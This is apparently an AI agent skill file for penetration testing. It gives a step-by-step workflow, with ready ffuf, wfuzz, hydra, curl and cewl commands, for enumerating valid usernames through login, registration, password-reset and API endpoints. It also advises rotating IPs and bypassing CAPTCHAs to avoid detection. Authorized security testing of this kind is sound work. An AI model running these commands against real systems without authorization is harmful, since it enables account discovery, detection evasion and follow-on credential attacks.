---
name: user-enumeration
description: >
  Enumerate valid usernames through web application login, registration, and password reset
  functionality by analyzing response differences in timing, error messages, and status codes.
  Use when enumerating valid usernames through web application functionality.
---

# User Enumeration

## Purpose

Identify valid user accounts in a web application by exploiting differences in how the application
responds to valid versus invalid usernames. These differences manifest as variations in error
messages, HTTP status codes, response times, response body length, or redirect behavior across
login forms, registration pages, password reset flows, and API endpoints.

## Prerequisites

- Target web application URL with authentication functionality identified
- Authorization to perform enumeration (in-scope confirmation)
- Username wordlists prepared (SecLists, custom generation)
- Proxy tool configured (Burp Suite or similar)
- CLI fuzzing tools installed: ffuf, wfuzz, or hydra
- Network conditions stable enough to measure timing differences

## Core Workflow

### Phase 1: Manual Baseline Analysis

1. Submit a known-invalid username and record the full response:
   - HTTP status code
   - Response body content and length
   - Response headers (especially Set-Cookie, Location)
   - Response time in milliseconds
2. If a known-valid account exists (e.g., admin), submit it and compare:
   ```
   # Record baseline for invalid user
   curl -s -o /dev/null -w "Status: %{http_code}\nSize: %{size_download}\nTime: %{time_total}\n" \
     -X POST https://target.com/login \
     -d "username=definitelyinvalid&password=test123"

   # Record baseline for suspected valid user
   curl -s -o /dev/null -w "Status: %{http_code}\nSize: %{size_download}\nTime: %{time_total}\n" \
     -X POST https://target.com/login \
     -d "username=admin&password=test123"
   ```
3. Document every observable difference between valid and invalid username responses.

### Phase 2: Login Page Enumeration

1. Identify the login endpoint and required parameters via Burp proxy.
2. Test for error message differences:
   - "User not found" vs "Invalid password" indicates enumeration is possible
   - Identical messages like "Invalid credentials" may still differ in response length
3. Run automated enumeration with ffuf:
   ```
   ffuf -w /usr/share/seclists/Usernames/Names/names.txt \
     -u https://target.com/login \
     -X POST \
     -d "username=FUZZ&password=invalidpass" \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -mr "Invalid password" \
     -o login-enum-results.json
   ```
4. Filter by response size if messages appear identical:
   ```
   ffuf -w /usr/share/seclists/Usernames/Names/names.txt \
     -u https://target.com/login \
     -X POST \
     -d "username=FUZZ&password=invalidpass" \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -fs 3420 \
     -o login-enum-size-filter.json
   ```
5. Use wfuzz for response code filtering:
   ```
   wfuzz -w /usr/share/seclists/Usernames/Names/names.txt \
     -d "username=FUZZ&password=invalidpass" \
     --hc 200 \
     https://target.com/login
   ```

### Phase 3: Registration Page Enumeration

1. Locate the registration endpoint and identify required fields.
2. Submit usernames to check if the application reports "username already taken":
   ```
   ffuf -w /usr/share/seclists/Usernames/Names/names.txt \
     -u https://target.com/register \
     -X POST \
     -d "username=FUZZ&email=test@test.com&password=Test1234!" \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -mr "already taken|already exists|username unavailable" \
     -o registration-enum-results.json
   ```
3. Check for real-time username availability endpoints:
   ```
   ffuf -w /usr/share/seclists/Usernames/Names/names.txt \
     -u "https://target.com/api/check-username?username=FUZZ" \
     -mr "\"available\":false" \
     -o api-username-check.json
   ```
4. Test JSON API endpoints for registration:
   ```
   ffuf -w /usr/share/seclists/Usernames/Names/names.txt \
     -u https://target.com/api/register \
     -X POST \
     -H "Content-Type: application/json" \
     -d '{"username":"FUZZ","email":"t@t.com","password":"Test1234!"}' \
     -mr "username.*taken" \
     -o api-register-enum.json
   ```

### Phase 4: Password Reset Enumeration

1. Identify the password reset endpoint and submission flow.
2. Test for differences in responses to valid vs invalid emails/usernames:
   ```
   ffuf -w /usr/share/seclists/Usernames/Names/names.txt \
     -u https://target.com/forgot-password \
     -X POST \
     -d "email=FUZZ@target.com" \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -fs 2890 \
     -o password-reset-enum.json
   ```
3. Measure timing differences in reset responses (database lookup vs no-op):
   ```
   for user in admin root test john; do
     echo -n "$user: "
     curl -s -o /dev/null -w "%{time_total}" \
       -X POST https://target.com/forgot-password \
       -d "username=$user"
     echo ""
   done
   ```

### Phase 5: Timing-Based Enumeration

1. Identify endpoints where valid usernames trigger additional server-side processing
   (password hashing, database lookups, email sending).
2. Collect multiple samples per username to account for network jitter:
   ```
   for i in $(seq 1 10); do
     curl -s -o /dev/null -w "%{time_total}\n" \
       -X POST https://target.com/login \
       -d "username=admin&password=wrongpass"
   done > timing-admin.txt

   for i in $(seq 1 10); do
     curl -s -o /dev/null -w "%{time_total}\n" \
       -X POST https://target.com/login \
       -d "username=nonexistent99&password=wrongpass"
   done > timing-invalid.txt
   ```
3. Compare average response times; differences above 100ms are typically significant.
4. Use Burp Intruder with "Response received" column sorted to identify outliers.
5. Hydra for timing-based enumeration via brute-force response analysis:
   ```
   # Hydra can reveal valid usernames via different response times or error messages
   hydra -L /usr/share/seclists/Usernames/Names/names.txt \
     -p invalidpassword123 \
     target.com http-post-form \
     "/login:username=^USER^&password=^PASS^:Invalid password" \
     -t 4 -f -o hydra-enum-results.txt

   # Hydra SSH enumeration (timing differences)
   hydra -L usernames.txt -p test ssh://target.com -t 4
   ```
6. ffuf for response-based user enumeration:
   ```
   # Enumerate valid users by matching "Invalid password" (means user exists)
   ffuf -u https://target.com/login \
     -X POST \
     -d "username=FUZZ&password=invalidpass" \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -w /usr/share/seclists/Usernames/Names/names.txt \
     -mr "Invalid password" \
     -o ffuf-user-enum.json

   # Enumerate by response size difference
   ffuf -u https://target.com/login \
     -X POST \
     -d "username=FUZZ&password=invalidpass" \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -w /usr/share/seclists/Usernames/Names/names.txt \
     -fs 3420 \
     -o ffuf-user-enum-size.json
   ```
7. Burp Intruder for response analysis:
   - Load username wordlist into Intruder payload positions
   - Configure Grep-Match rules for response differences
   - Sort by response length, status code, or timing columns
   - Use "Response received" and "Response completed" timing to detect valid users

### Phase 6: Wordlist Optimization and Advanced Techniques

1. Generate target-specific wordlists:
   ```
   # Scrape names from company website / LinkedIn
   cewl https://target.com -d 2 -m 5 -w scraped-words.txt

   # Generate username formats from names
   # firstname, f.lastname, firstname.lastname, firstnamelastname
   python3 username-generator.py --names employees.txt --format all -o custom-users.txt
   ```
2. Combine with standard wordlists:
   ```
   cat custom-users.txt \
     /usr/share/seclists/Usernames/Names/names.txt \
     /usr/share/seclists/Usernames/top-usernames-shortlist.txt \
     | sort -u > combined-wordlist.txt
   ```
3. Test email format enumeration if email addresses are used as usernames:
   ```
   ffuf -w combined-wordlist.txt \
     -u https://target.com/login \
     -X POST \
     -d "email=FUZZ@target.com&password=invalid" \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -fs 1234 \
     -rate 10
   ```

### Phase 7: API-Based Enumeration

1. Test REST API authentication endpoints:
   ```
   ffuf -w combined-wordlist.txt \
     -u https://target.com/api/v1/auth/login \
     -X POST \
     -H "Content-Type: application/json" \
     -d '{"username":"FUZZ","password":"invalid"}' \
     -fc 429 \
     -fs 45 \
     -o api-enum-results.json
   ```
2. Check for verbose API error responses that leak user existence.
3. Test GraphQL login mutations for differential error messages.
4. Enumerate OAuth/SSO endpoints for user existence disclosure.

## Quick Reference

| Technique               | Tool            | Key Indicator                         |
|--------------------------|-----------------|---------------------------------------|
| Error message diffing    | Burp Intruder   | Different text for valid/invalid user |
| Response-based enum      | ffuf -mr        | Match regex for valid user response   |
| Response size filtering  | ffuf -fs        | Byte-length difference in responses   |
| Status code filtering    | wfuzz --hc      | Different HTTP codes returned         |
| Timing analysis          | curl -w         | >100ms difference in response time    |
| Hydra timing enum        | hydra           | Different error for valid/invalid user|
| Registration check       | ffuf -mr        | "Already exists" message              |
| Password reset diffing   | ffuf -fs        | Response length variation             |
| API endpoint testing     | ffuf -fc        | Verbose JSON error differences        |
| Username availability    | curl/ffuf       | Boolean API response differences      |

## Recommended Tools

| Tool | Purpose | Install |
|------|---------|---------|
| **ffuf** | Response-based user enumeration | `apt install ffuf` |
| **wfuzz** | Web fuzzer with response filtering | `pip install wfuzz` |
| **hydra** | Login brute force | `apt install hydra` |
| **patator** | Multi-purpose brute-forcer | `apt install patator` |
| **Burp Suite** | Intruder-based enumeration | Commercial / Community |

> See `/skills/00-tools-reference/SKILL.md` for full tool documentation.

## Constraints

- Rate limit requests to avoid account lockout and detection (typically 5-10 req/s max)
- Respect account lockout policies; stop if lockout messages appear
- Anti-CSRF tokens must be extracted and included in each request
- CAPTCHA-protected forms require manual or bypass approaches before fuzzing
- WAF/IPS may block high-volume enumeration; rotate source IPs or reduce rate
- Always operate within authorized scope and rules of engagement
- Document all discovered valid usernames for the final report
- Do not attempt password spraying or brute-forcing without explicit authorization
- Timing-based enumeration requires stable network conditions for reliable results
